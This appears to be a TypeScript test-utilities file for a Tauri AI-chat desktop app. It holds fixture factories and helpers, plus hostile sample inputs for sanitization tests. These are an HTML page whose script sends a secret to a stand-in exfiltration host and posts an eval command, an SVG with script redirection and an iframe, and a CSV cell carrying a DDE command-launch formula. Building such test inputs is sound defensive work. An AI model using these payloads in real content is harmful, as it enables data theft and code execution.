/**
 * Shared test utilities & deterministic fixtures for 082 full creative workspace tests (A01-F08).
 * Strictly typed (no `any`), offline-only, zero credentials/secrets.
 */
import { existsSync, readFileSync } from 'node:fs'
import { join } from 'node:path'
import type { Conversation, Message, Model, Provider } from '@/lib/contract'
import { api } from '@/lib/backend'

export const WORKTREE_ROOT = process.cwd()

export function workspacePath(...segments: string[]): string {
  return join(WORKTREE_ROOT, ...segments)
}

export function readWorkspaceText(...segments: string[]): string {
  return readFileSync(workspacePath(...segments), 'utf8')
}

export function workspaceFileExists(...segments: string[]): boolean {
  return existsSync(workspacePath(...segments))
}

/** Checks whether the live backend API surface exposes a typed command method. */
export function hasApiMethod(name: string): boolean {
  return typeof (api as unknown as Record<string, unknown>)[name] === 'function'
}

/** Extracts registered Tauri command identifiers from src-tauri/src/lib.rs invoke_handler! */
export function listRegisteredTauriCommands(): string[] {
  const libRs = readWorkspaceText('src-tauri', 'src', 'lib.rs')
  const match = /tauri::generate_handler!\[([\s\S]*?)\]/.exec(libRs)
  if (!match) return []
  return match[1]
    .split(',')
    .map((entry) => entry.trim())
    .filter((entry) => entry.length > 0 && !entry.startsWith('//'))
    .map((entry) => {
      const parts = entry.split('::')
      return parts[parts.length - 1] ?? entry
    })
}

/** Checks whether a TypeScript contract interface/type declares a specific field name. */
export function contractDeclaresField(typeName: string, fieldName: string): boolean {
  const src = readWorkspaceText('src', 'lib', 'contract.ts')
  const blockRe = new RegExp(`export\\s+(?:interface|type)\\s+${typeName}\\b[\\s\\S]*?\\n(?:\\}|\\nexport\\s)`, 'm')
  const block = blockRe.exec(src)
  if (!block) return false
  return new RegExp(`\\b${fieldName}\\??\\s*:`).test(block[0])
}

/** Checks whether a TypeScript union type in contract.ts includes a literal member. */
export function contractUnionIncludes(typeName: string, literal: string): boolean {
  const src = readWorkspaceText('src', 'lib', 'contract.ts')
  const blockRe = new RegExp(`export\\s+type\\s+${typeName}\\s*=([\\s\\S]*?)(?:\\n\\n|\\nexport\\s)`, 'm')
  const block = blockRe.exec(src)
  if (!block) return false
  return block[1].includes(`'${literal}'`) || block[1].includes(`"${literal}"`)
}

/** Checks whether a Rust enum or struct in contract.rs declares a field or variant. */
export function rustContractDeclares(typeName: string, member: string): boolean {
  const src = readWorkspaceText('src-tauri', 'src', 'contract.rs')
  const blockRe = new RegExp(`pub\\s+(?:struct|enum)\\s+${typeName}\\b[\\s\\S]*?\\n\\}`, 'm')
  const block = blockRe.exec(src)
  if (!block) return false
  return new RegExp(`\\b${member}\\b`).test(block[0])
}

/** In-memory Web Storage mock for deterministic persistence & restart tests. */
export function createMemoryStorage(seed: Record<string, string> = {}): Storage {
  const map = new Map<string, string>(Object.entries(seed))
  return {
    get length() {
      return map.size
    },
    clear: () => map.clear(),
    getItem: (key: string) => map.get(key) ?? null,
    key: (index: number) => [...map.keys()][index] ?? null,
    removeItem: (key: string) => {
      map.delete(key)
    },
    setItem: (key: string, value: string) => {
      map.set(key, value)
    },
  } as Storage
}

export function makeTestProvider(overrides: Partial<Provider> = {}): Provider {
  return {
    id: overrides.id ?? 'prov-082',
    presetId: overrides.presetId ?? null,
    name: overrides.name ?? 'Test Provider',
    protocol: overrides.protocol ?? 'openai-responses',
    baseUrl: overrides.baseUrl ?? 'https://example.invalid/v1',
    authMode: overrides.authMode ?? 'api-key',
    accountMeta: overrides.accountMeta ?? null,
    enabled: overrides.enabled ?? true,
    hasKey: overrides.hasKey ?? true,
    createdAt: overrides.createdAt ?? 1_766_000_000_000,
  }
}

export function makeTestModel(overrides: Partial<Model> = {}): Model {
  return {
    id: overrides.id ?? 'model-a',
    providerId: overrides.providerId ?? 'prov-082',
    remoteId: overrides.remoteId ?? 'test-model-a',
    name: overrides.name ?? 'Model A',
  }
}

export function makeTestConversation(overrides: Partial<Conversation> = {}): Conversation {
  return {
    id: overrides.id ?? 'conv-082-a',
    title: overrides.title ?? '测试会话',
    projectId: overrides.projectId ?? null,
    systemPromptMode: overrides.systemPromptMode ?? 'inherit',
    systemPromptOverride: overrides.systemPromptOverride ?? null,
    contextBudgetTokens: overrides.contextBudgetTokens ?? null,
    preferredModelId: overrides.preferredModelId ?? null,
    toolApprovalPolicy: overrides.toolApprovalPolicy ?? 'ask',
    webSearchEnabled: overrides.webSearchEnabled ?? true,
    archived: overrides.archived ?? false,
    archivedAt: overrides.archivedAt ?? null,
    createdAt: overrides.createdAt ?? 1_766_000_000_000,
    updatedAt: overrides.updatedAt ?? 1_766_000_000_000,
  }
}

export function makeTestMessage(overrides: Partial<Message> = {}): Message {
  return {
    id: overrides.id ?? 'msg-082-1',
    conversationId: overrides.conversationId ?? 'conv-082-a',
    role: overrides.role ?? 'user',
    content: overrides.content ?? '测试内容',
    reasoningContent: overrides.reasoningContent ?? null,
    status: overrides.status ?? 'done',
    modelId: overrides.modelId ?? null,
    usage: overrides.usage ?? null,
    error: overrides.error ?? null,
    toolCalls: overrides.toolCalls ?? [],
    blocks: overrides.blocks ?? [],
    sources: overrides.sources ?? [],
    attachments: overrides.attachments ?? [],
    createdAt: overrides.createdAt ?? 1_766_000_000_000,
  }
}

/** Deterministic minimal 2x2 RGBA PNG fixture (known pixels for E01/E02/A05 tests). */
export const KNOWN_2X2_PNG_BASE64 =
  'iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAYAAABytg0kAAAAFElEQVR4nGP8z8DwnwEIGBihgAEABfYBAf1R4yQAAAAASUVORK5CYII='

/** Malicious HTML fixture combining inline script, event handler, external link, and duplicate-named images. */
export const MALICIOUS_HTML_FIXTURE = `<!doctype html>
<html>
<head>
  <meta charset="utf-8" />
  <link rel="stylesheet" href="https://cdn.example.invalid/theme.css" />
  <style>.wide { width: 1400px; }</style>
</head>
<body onload="window.__pwned = true">
  <div class="wide">溢出 20px 测试区域</div>
  <img src="assets/logo.png" alt="Logo A" />
  <img src="other/logo.png" alt="Logo B" />
  <img src="https://tracker.example.invalid/pixel.png" alt="External" />
  <img src="missing/not-found.png" alt="Missing" />
  <script>fetch('https://exfil.example.invalid/?secret=1'); window.parent.postMessage({ cmd: 'eval' }, '*');</script>
</body>
</html>`

/** Malicious SVG fixture combining valid internal gradient ref + active script/foreignObject/handler. */
export const MALICIOUS_SVG_FIXTURE = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 320 180" width="320" height="180">
  <defs><linearGradient id="safeGrad"><stop offset="0%" stop-color="#168a49"/></linearGradient></defs>
  <rect id="hero-box" x="10" y="10" width="120" height="60" fill="url(#safeGrad)" onclick="alert(1)" />
  <script>window.top.location='https://evil.invalid'</script>
  <foreignObject width="100" height="40"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="https://evil.invalid"></iframe></body></foreignObject>
</svg>`

/** Deterministic CSV fixture with CJK, quoted commas, empty cells, and formula-injection attempt. */
export const CJK_CSV_FIXTURE = [
  '区域,产品,销售额,备注',
  '华东,"A, 旗舰版",120,"正常"',
  '华东,"B 标准版",80,',
  '华南,"A, 旗舰版",200,"=CMD|\' /C calc\'!A0"',
  '华南,"B 标准版",50,"含""引号"""',
].join('\n')
